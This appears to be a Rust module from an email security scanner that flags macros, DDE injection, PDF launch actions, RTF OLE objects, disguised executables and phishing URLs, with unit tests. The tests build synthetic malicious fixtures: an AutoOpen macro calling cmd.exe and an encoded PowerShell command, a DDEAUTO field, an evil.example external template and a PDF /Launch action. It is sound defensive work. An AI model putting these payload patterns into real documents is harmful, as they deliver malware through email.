//! Deep attachment, OOXML/OLE2 macro, PDF, phishing URL, and ClamAV security inspection
//! (modern Rust replacement for Mailcow Olefy + olevba).

pub mod archive;
pub mod clamav;
pub mod magic;
pub mod ole2;
pub mod pdf;
pub mod phishing;

use async_trait::async_trait;
use mxshield_core::config::InspectConfig;
use mxshield_core::{Attachment, MxShieldError, ParsedMessage, Rule, ScanContext, SymbolHit};
use serde::{Deserialize, Serialize};

pub use archive::{
    inspect_zip_or_ooxml, inspect_zip_or_ooxml_with_depth, ArchiveFindings,
    DEFAULT_MAX_ARCHIVE_DEPTH,
};
pub use clamav::{ClamAvClient, ClamAvEndpoint, ClamAvRule, ClamAvVerdict};
pub use magic::{
    detect_magic, file_extension, has_double_extension, is_dangerous_extension,
    is_magic_extension_mismatch, MagicKind,
};
pub use ole2::{build_synthetic_ole2_with_vba, inspect_ole2, Ole2DirEntry, Ole2Findings};
pub use pdf::{inspect_pdf, PdfFindings};
pub use phishing::inspect_urls;

/// Detailed inspection summary for a single MIME attachment.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AttachmentReport {
    pub filename: String,
    pub content_type: String,
    pub size_bytes: usize,
    pub detected_magic: String,
    pub symbols: Vec<SymbolHit>,
}

/// Full message inspection report (used by CLI inspect command and InspectRule).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InspectionReport {
    pub attachments: Vec<AttachmentReport>,
    pub url_symbols: Vec<SymbolHit>,
}

/// Findings from RTF embedded object and OLE2 payload inspection.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct RtfFindings {
    pub is_rtf: bool,
    pub has_embedded_object: bool,
    pub has_suspicious_ole: bool,
}

fn is_rtf_payload(data: &[u8]) -> bool {
    data.len() >= 5 && data.starts_with(b"{\\rtf")
}

/// Inspect an RTF document for embedded OLE objects, ActiveX controls, and hex-encoded OLE2/Equation payloads.
pub fn inspect_rtf(data: &[u8]) -> RtfFindings {
    if !is_rtf_payload(data) {
        return RtfFindings::default();
    }
    let slice = &data[..data.len().min(2 * 1024 * 1024)];
    let lower = String::from_utf8_lossy(slice).to_ascii_lowercase();
    let has_embedded_object = lower.contains("\\object")
        || lower.contains("\\objdata")
        || lower.contains("\\objocx")
        || lower.contains("\\objemb");
    let has_suspicious_ole = has_embedded_object
        && (lower.contains("d0cf11e0")
            || lower.contains("equation.3")
            || lower.contains("package")
            || lower.contains("\\objautlink")
            || lower.contains("\\objupdate"));
    RtfFindings {
        is_rtf: true,
        has_embedded_object,
        has_suspicious_ole,
    }
}

/// Run deep attachment & URL inspection against a ParsedMessage.
pub fn inspect_message(msg: &ParsedMessage, config: &InspectConfig) -> InspectionReport {
    let attachments = msg
        .attachments
        .iter()
        .map(|att| inspect_attachment(att, config))
        .collect();
    let url_symbols = if config.check_phishing_urls {
        inspect_urls(&msg.urls)
    } else {
        Vec::new()
    };

    InspectionReport {
        attachments,
        url_symbols,
    }
}

/// Inspect an individual MIME attachment.
pub fn inspect_attachment(att: &Attachment, config: &InspectConfig) -> AttachmentReport {
    let filename = att
        .filename
        .clone()
        .unwrap_or_else(|| "<unnamed>".to_string());
    let detected = detect_magic(&att.data);
    let mut symbols = Vec::new();

    if has_double_extension(&filename) {
        symbols.push(
            SymbolHit::new(
                "DOUBLE_EXTENSION",
                5.0,
                format!("Attachment {filename} has a disguised double extension"),
            )
            .with_option(&filename),
        );
    }

    if let Some(ext) = file_extension(&filename) {
        if is_dangerous_extension(&ext) {
            symbols.push(
                SymbolHit::new(
                    "DANGEROUS_EXTENSION",
                    6.0,
                    format!(
                        "Attachment {filename} has dangerous executable/script extension .{ext}"
                    ),
                )
                .with_option(&filename),
            );
        }
        if is_magic_extension_mismatch(&ext, detected) {
            symbols.push(
                SymbolHit::new(
                    "MAGIC_MISMATCH",
                    6.5,
                    format!(
                        "Attachment {filename} magic bytes ({detected:?}) mismatch declared extension .{ext}"
                    ),
                )
                .with_option(&filename),
            );
        }
    }

    // MIME Content-Type vs magic-byte mismatch for executables masquerading as documents/images.
    let ct_lower = att.content_type.to_ascii_lowercase();
    if matches!(detected, MagicKind::PeExecutable | MagicKind::ElfExecutable)
        && (ct_lower.starts_with("application/pdf")
            || ct_lower.starts_with("image/")
            || ct_lower.starts_with("text/"))
    {
        symbols.push(
            SymbolHit::new(
                "MIME_MAGIC_MISMATCH",
                7.0,
                format!(
                    "Attachment {filename} declares {ct_lower} but contains executable binary ({detected:?})"
                ),
            )
            .with_option(&filename),
        );
    }

    // ZIP / OOXML inspection
    if detected == MagicKind::ZipOrOoxml {
        if let Some(zf) = inspect_zip_or_ooxml_with_depth(
            &att.data,
            config.max_archive_entries,
            config.max_compression_ratio,
            config.max_uncompressed_bytes,
            config.max_archive_depth,
        ) {
            if zf.has_vba_macro {
                symbols.push(
                    SymbolHit::new(
                        "OOXML_VBA_MACRO",
                        7.0,
                        format!("OOXML archive {filename} contains embedded VBA macro project"),
                    )
                    .with_option(&filename),
                );
            }
            if zf.has_external_template {
                symbols.push(
                    SymbolHit::new(
                        "OOXML_EXTERNAL_TEMPLATE",
                        6.0,
                        format!("OOXML archive {filename} references external XML relationship"),
                    )
                    .with_option(&filename),
                );
            }
            if zf.has_dde_injection {
                symbols.push(
                    SymbolHit::new(
                        "OOXML_DDE_INJECTION",
                        6.5,
                        format!(
                            "OOXML archive {filename} contains DDE/formula injection in {:?}",
                            zf.dde_entries
                        ),
                    )
                    .with_option(&filename),
                );
            }
            if zf.has_encrypted_entry && config.reject_encrypted_archives {
                symbols.push(
                    SymbolHit::new(
                        "ENCRYPTED_ARCHIVE",
                        4.0,
                        format!("Archive {filename} contains encrypted entries"),
                    )
                    .with_option(&filename),
                );
            }
            if zf.zip_bomb_suspected {
                symbols.push(
                    SymbolHit::new(
                        "ZIP_BOMB_SUSPECTED",
                        8.0,
                        format!("Archive {filename} exceeds safe entry count/ratio/size limits"),
                    )
                    .with_option(&filename),
                );
            }
            if zf.nested_depth_exceeded {
                symbols.push(
                    SymbolHit::new(
                        "NESTED_ARCHIVE_DEPTH_EXCEEDED",
                        5.5,
                        format!("Archive {filename} exceeds maximum nested recursion depth"),
                    )
                    .with_option(&filename),
                );
            }
            if !zf.dangerous_entries.is_empty() {
                symbols.push(
                    SymbolHit::new(
                        "ARCHIVE_DANGEROUS_PAYLOAD",
                        7.5,
                        format!(
                            "Archive {filename} contains dangerous entries: {:?}",
                            zf.dangerous_entries
                        ),
                    )
                    .with_option(&filename),
                );
            }
        }
    }

    // Legacy OLE2 CFBF inspection
    if detected == MagicKind::Ole2 {
        let ole = inspect_ole2(&att.data);
        if ole.has_vba_macro {
            symbols.push(
                SymbolHit::new(
                    "OLE2_VBA_MACRO",
                    7.0,
                    format!("OLE2 document {filename} contains VBA macro storages"),
                )
                .with_option(&filename),
            );
        }
        if !ole.suspicious_keywords.is_empty() {
            symbols.push(
                SymbolHit::new(
                    "OLE2_SUSPICIOUS_MACRO_CODE",
                    4.0,
                    format!(
                        "OLE2 document {filename} contains suspicious VBA keywords: {:?}",
                        ole.suspicious_keywords
                    ),
                )
                .with_option(&filename),
            );
        }
    }

    // PDF stream / dictionary inspection
    if config.check_pdf && detected == MagicKind::Pdf {
        let pf = inspect_pdf(&att.data);
        if pf.has_javascript {
            symbols.push(
                SymbolHit::new(
                    "PDF_JAVASCRIPT",
                    5.5,
                    format!("PDF attachment {filename} contains /JavaScript or /JS action"),
                )
                .with_option(&filename),
            );
        }
        if pf.has_open_action {
            symbols.push(
                SymbolHit::new(
                    "PDF_OPEN_ACTION",
                    3.0,
                    format!("PDF attachment {filename} contains /OpenAction or /AA trigger"),
                )
                .with_option(&filename),
            );
        }
        if pf.has_launch_action {
            symbols.push(
                SymbolHit::new(
                    "PDF_LAUNCH_ACTION",
                    7.0,
                    format!("PDF attachment {filename} contains /Launch execution action"),
                )
                .with_option(&filename),
            );
        }
        if pf.has_embedded_file {
            symbols.push(
                SymbolHit::new(
                    "PDF_EMBEDDED_FILE",
                    3.5,
                    format!("PDF attachment {filename} contains /EmbeddedFile stream"),
                )
                .with_option(&filename),
            );
        }
    }

    // RTF embedded object / OLE2 exploit heuristics
    if config.check_rtf && is_rtf_payload(&att.data) {
        let rtf = inspect_rtf(&att.data);
        if rtf.has_embedded_object {
            symbols.push(
                SymbolHit::new(
                    "RTF_EMBEDDED_OBJECT",
                    5.0,
                    format!("RTF attachment {filename} contains embedded OLE/ActiveX object"),
                )
                .with_option(&filename),
            );
        }
        if rtf.has_suspicious_ole {
            symbols.push(
                SymbolHit::new(
                    "RTF_SUSPICIOUS_OLE",
                    7.5,
                    format!("RTF attachment {filename} contains suspicious OLE2/Equation payload"),
                )
                .with_option(&filename),
            );
        }
    }

    AttachmentReport {
        filename,
        content_type: att.content_type.clone(),
        size_bytes: att.data.len(),
        detected_magic: format!("{detected:?}"),
        symbols,
    }
}

/// ScoringEngine Rule executing deep attachment, macro, PDF, and phishing URL inspection.
#[derive(Debug, Clone)]
pub struct InspectRule {
    config: InspectConfig,
}

impl InspectRule {
    /// Construct a new InspectRule with the provided configuration.
    pub fn new(config: InspectConfig) -> Self {
        Self { config }
    }
}

#[async_trait]
impl Rule for InspectRule {
    fn name(&self) -> &'static str {
        "inspect"
    }

    #[tracing::instrument(skip(self, ctx), fields(attachments = ctx.message.attachments.len()))]
    async fn evaluate(&self, ctx: &ScanContext) -> Result<Vec<SymbolHit>, MxShieldError> {
        if !self.config.enabled {
            return Ok(Vec::new());
        }
        let report = inspect_message(&ctx.message, &self.config);
        let mut hits = Vec::new();
        for att in report.attachments {
            hits.extend(att.symbols);
        }
        hits.extend(report.url_symbols);
        Ok(hits)
    }
}

#[cfg(test)]
mod tests {
    use std::io::{Cursor, Write};

    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    use super::*;

    #[test]
    fn detects_ooxml_vba_macro_dde_external_rels_and_embedded_exe() {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zip = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default();
            zip.start_file("word/vbaProject.bin", opts).expect("start");
            let ole =
                build_synthetic_ole2_with_vba(br#"Sub AutoOpen(): Shell("cmd.exe"): End Sub"#);
            zip.write_all(&ole).expect("write");

            zip.start_file("word/_rels/document.xml.rels", opts)
                .expect("start rels");
            zip.write_all(
                br#"<Relationship Target="https://evil.example/t.dotm" TargetMode="External"/>"#,
            )
            .expect("write rels");

            zip.start_file("word/document.xml", opts)
                .expect("start doc");
            zip.write_all(b"<w:instrText>DDEAUTO c:\\windows\\system32\\cmd.exe</w:instrText>")
                .expect("write doc");

            zip.start_file("payload.exe", opts).expect("start exe");
            zip.write_all(b"MZfake").expect("write exe");
            zip.finish().expect("finish");
        }

        let att = Attachment {
            filename: Some("invoice.docm".into()),
            content_type: "application/vnd.ms-word.document.macroEnabled.12".into(),
            content_disposition: Some("attachment".into()),
            data: buf.into_inner(),
        };
        let report = inspect_attachment(&att, &InspectConfig::default());
        assert!(report.symbols.iter().any(|s| s.name == "OOXML_VBA_MACRO"));
        assert!(report
            .symbols
            .iter()
            .any(|s| s.name == "OOXML_EXTERNAL_TEMPLATE"));
        assert!(report
            .symbols
            .iter()
            .any(|s| s.name == "OOXML_DDE_INJECTION"));
        assert!(report
            .symbols
            .iter()
            .any(|s| s.name == "ARCHIVE_DANGEROUS_PAYLOAD"));
    }

    #[test]
    fn real_ole2_cfbf_parser_detects_vba_storages_and_stream_code() {
        let ole = build_synthetic_ole2_with_vba(
            br#"Sub AutoOpen()
CreateObject("WScript.Shell").Run "powershell -enc ..."
End Sub"#,
        );
        let parsed = inspect_ole2(&ole);
        assert!(parsed.is_ole2);
        assert_eq!(parsed.sector_size, 512);
        assert!(parsed.directory_entries.iter().any(|d| d == "Macros"));
        assert!(parsed.directory_entries.iter().any(|d| d == "VBA"));
        assert!(parsed.directory_entries.iter().any(|d| d == "AutoOpen"));
        assert!(parsed.has_vba_macro);
        assert!(parsed.suspicious_keywords.iter().any(|k| k == "powershell"));
    }

    #[test]
    fn detects_pdf_javascript_open_action_launch_and_embedded_file() {
        let pdf_bytes = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /Launch (cmd.exe) /EmbeddedFile 2 0 R /URI (https://evil.example) >> endobj\n%%EOF";
        let att = Attachment {
            filename: Some("statement.pdf".into()),
            content_type: "application/pdf".into(),
            content_disposition: Some("attachment".into()),
            data: pdf_bytes.to_vec(),
        };
        let report = inspect_attachment(&att, &InspectConfig::default());
        assert!(report.symbols.iter().any(|s| s.name == "PDF_JAVASCRIPT"));
        assert!(report.symbols.iter().any(|s| s.name == "PDF_OPEN_ACTION"));
        assert!(report.symbols.iter().any(|s| s.name == "PDF_LAUNCH_ACTION"));
        assert!(report.symbols.iter().any(|s| s.name == "PDF_EMBEDDED_FILE"));
    }

    #[test]
    fn detects_magic_byte_mismatch_for_disguised_executable() {
        let att = Attachment {
            filename: Some("invoice.pdf.exe".into()),
            content_type: "application/pdf".into(),
            content_disposition: Some("attachment".into()),
            data: b"MZ\x90\x00fakepe".to_vec(),
        };
        let report = inspect_attachment(&att, &InspectConfig::default());
        assert!(report.symbols.iter().any(|s| s.name == "DOUBLE_EXTENSION"));
        assert!(report
            .symbols
            .iter()
            .any(|s| s.name == "DANGEROUS_EXTENSION"));
        assert!(report
            .symbols
            .iter()
            .any(|s| s.name == "MIME_MAGIC_MISMATCH"));
    }

    #[test]
    fn detects_phishing_url_patterns() {
        let urls = vec![
            "http://198.51.100.7/login".to_string(),
            "https://xn--pple-43d.com/verify".to_string(),
        ];
        let hits = inspect_urls(&urls);
        assert!(hits.iter().any(|h| h.name == "URL_IP_LITERAL"));
        assert!(hits.iter().any(|h| h.name == "URL_PUNYCODE_IDN"));
    }

    #[tokio::test]
    async fn clamav_client_parses_instream_eicar_response() {
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("addr");

        tokio::spawn(async move {
            if let Ok((mut sock, _)) = listener.accept().await {
                let mut cmd = [0u8; 10];
                let _ = sock.read_exact(&mut cmd).await;
                let mut payload = Vec::new();
                loop {
                    let mut len_buf = [0u8; 4];
                    if sock.read_exact(&mut len_buf).await.is_err() {
                        break;
                    }
                    let len = u32::from_be_bytes(len_buf) as usize;
                    if len == 0 {
                        break;
                    }
                    let mut chunk = vec![0u8; len];
                    if sock.read_exact(&mut chunk).await.is_err() {
                        break;
                    }
                    payload.extend_from_slice(&chunk);
                }
                let resp: &[u8] = if payload.windows(5).any(|w| w == b"EICAR") {
                    b"stream: Eicar-Test-Signature FOUND\0"
                } else {
                    b"stream: OK\0"
                };
                let _ = sock.write_all(resp).await;
            }
        });

        let client = ClamAvClient::new(addr.to_string(), std::time::Duration::from_millis(2000));
        let verdict = client
            .scan_bytes(br"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
            .await
            .expect("scan");
        assert_eq!(
            verdict,
            ClamAvVerdict::Infected("Eicar-Test-Signature".into())
        );
    }

    #[tokio::test]
    async fn clamav_ping_version_multichunk_unix_socket_and_fail_policies() {
        use mxshield_core::config::ClamAvConfig;

        // 1. Live TCP mock clamd supporting PING, VERSION, and multi-chunk INSTREAM
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
        let addr = listener.local_addr().expect("addr");

        tokio::spawn(async move {
            for _ in 0..3 {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                let mut cmd_buf = Vec::new();
                loop {
                    let mut b = [0u8; 1];
                    if sock.read_exact(&mut b).await.is_err() || b[0] == 0 {
                        break;
                    }
                    cmd_buf.push(b[0]);
                }
                match cmd_buf.as_slice() {
                    b"zPING" => {
                        let _ = sock.write_all(b"PONG\0").await;
                    }
                    b"zVERSION" => {
                        let _ = sock.write_all(b"ClamAV 1.4.0/27400\0").await;
                    }
                    b"zINSTREAM" => {
                        let mut payload = Vec::new();
                        loop {
                            let mut len_buf = [0u8; 4];
                            if sock.read_exact(&mut len_buf).await.is_err() {
                                break;
                            }
                            let len = u32::from_be_bytes(len_buf) as usize;
                            if len == 0 {
                                break;
                            }
                            let mut chunk = vec![0u8; len];
                            if sock.read_exact(&mut chunk).await.is_err() {
                                break;
                            }
                            payload.extend_from_slice(&chunk);
                        }
                        let resp: &[u8] =
                            if payload.len() > 16384 && payload.windows(5).any(|w| w == b"EICAR") {
                                b"stream: MultiChunk.EICAR FOUND\0"
                            } else {
                                b"stream: OK\0"
                            };
                        let _ = sock.write_all(resp).await;
                    }
                    _ => {}
                }
            }
        });

        let client = ClamAvClient::new(addr.to_string(), std::time::Duration::from_secs(2));
        assert!(client.ping().await.expect("ping"));
        assert!(client
            .version()
            .await
            .expect("version")
            .starts_with("ClamAV 1.4.0"));

        let mut big_payload = vec![b'A'; 20_000];
        big_payload.extend_from_slice(b"EICAR");
        assert_eq!(
            client.scan_bytes(&big_payload).await.expect("multichunk"),
            ClamAvVerdict::Infected("MultiChunk.EICAR".into())
        );

        // 2. Unix domain socket clamd test
        #[cfg(unix)]
        {
            use tokio::net::UnixListener;
            let sock_path =
                std::env::temp_dir().join(format!("mxshield_clamd_{}.sock", std::process::id()));
            let _ = std::fs::remove_file(&sock_path);
            let ulistener = UnixListener::bind(&sock_path).expect("bind unix");
            tokio::spawn(async move {
                if let Ok((mut sock, _)) = ulistener.accept().await {
                    let mut cmd = [0u8; 6];
                    let _ = sock.read_exact(&mut cmd).await;
                    let _ = sock.write_all(b"PONG\0").await;
                }
            });
            let uclient = ClamAvClient::new_unix(&sock_path, std::time::Duration::from_secs(2));
            assert!(uclient.ping().await.expect("unix ping"));
            let _ = std::fs::remove_file(&sock_path);
        }

        // 3. Fail-open vs fail-closed policy when clamd is unreachable
        let raw = b"From: a@example.com\r\nSubject: Hi\r\n\r\nHello";
        let ctx = ScanContext::from_raw(raw.to_vec()).expect("ctx");

        let fail_open_rule = ClamAvRule::new(ClamAvConfig {
            enabled: true,
            address: "127.0.0.1:1".into(),
            unix_socket: None,
            timeout_ms: 200,
            fail_closed: false,
        });
        let hits_open = fail_open_rule.evaluate(&ctx).await.expect("fail open");
        assert!(hits_open.iter().any(|h| h.name == "CLAMAV_FAIL_OPEN"));

        let fail_closed_rule = ClamAvRule::new(ClamAvConfig {
            enabled: true,
            address: "127.0.0.1:1".into(),
            unix_socket: None,
            timeout_ms: 200,
            fail_closed: true,
        });
        let hits_closed = fail_closed_rule.evaluate(&ctx).await.expect("fail closed");
        assert!(hits_closed.iter().any(|h| h.name == "CLAMAV_SCAN_FAILED"));
    }

    #[test]
    fn nested_archive_depth_cap_and_rtf_embedded_ole2_heuristics() {
        use std::io::Write;
        use zip::write::SimpleFileOptions;

        let make_zip = |inner_name: &str, inner_bytes: &[u8]| -> Vec<u8> {
            let mut buf = std::io::Cursor::new(Vec::new());
            {
                let mut zw = zip::ZipWriter::new(&mut buf);
                zw.start_file(inner_name, SimpleFileOptions::default())
                    .expect("start");
                zw.write_all(inner_bytes).expect("write");
                zw.finish().expect("finish");
            }
            buf.into_inner()
        };

        let z3 = make_zip("payload.exe", b"MZtest");
        let z2 = make_zip("level3.zip", &z3);
        let z1 = make_zip("level2.zip", &z2);
        let z0 = make_zip("level1.zip", &z1);

        // Depth cap 2 should flag nested_depth_exceeded
        let findings =
            inspect_zip_or_ooxml_with_depth(&z0, 100, 100.0, 10_000_000, 2).expect("zip findings");
        assert!(findings.nested_depth_exceeded);

        // Depth cap 4 should reach payload.exe
        let deep =
            inspect_zip_or_ooxml_with_depth(&z0, 100, 100.0, 10_000_000, 4).expect("deep findings");
        assert!(!deep.nested_depth_exceeded);
        assert!(deep.dangerous_entries.iter().any(|e| e == "payload.exe"));

        // RTF embedded OLE2 heuristic
        let rtf_bytes =
            br"{\rtf1\ansi{\object\objemb{\*\objclass Equation.3}{\*\objdata d0cf11e0a1b11ae1}}}";
        let rtf = inspect_rtf(rtf_bytes);
        assert!(rtf.is_rtf);
        assert!(rtf.has_embedded_object);
        assert!(rtf.has_suspicious_ole);
    }
}
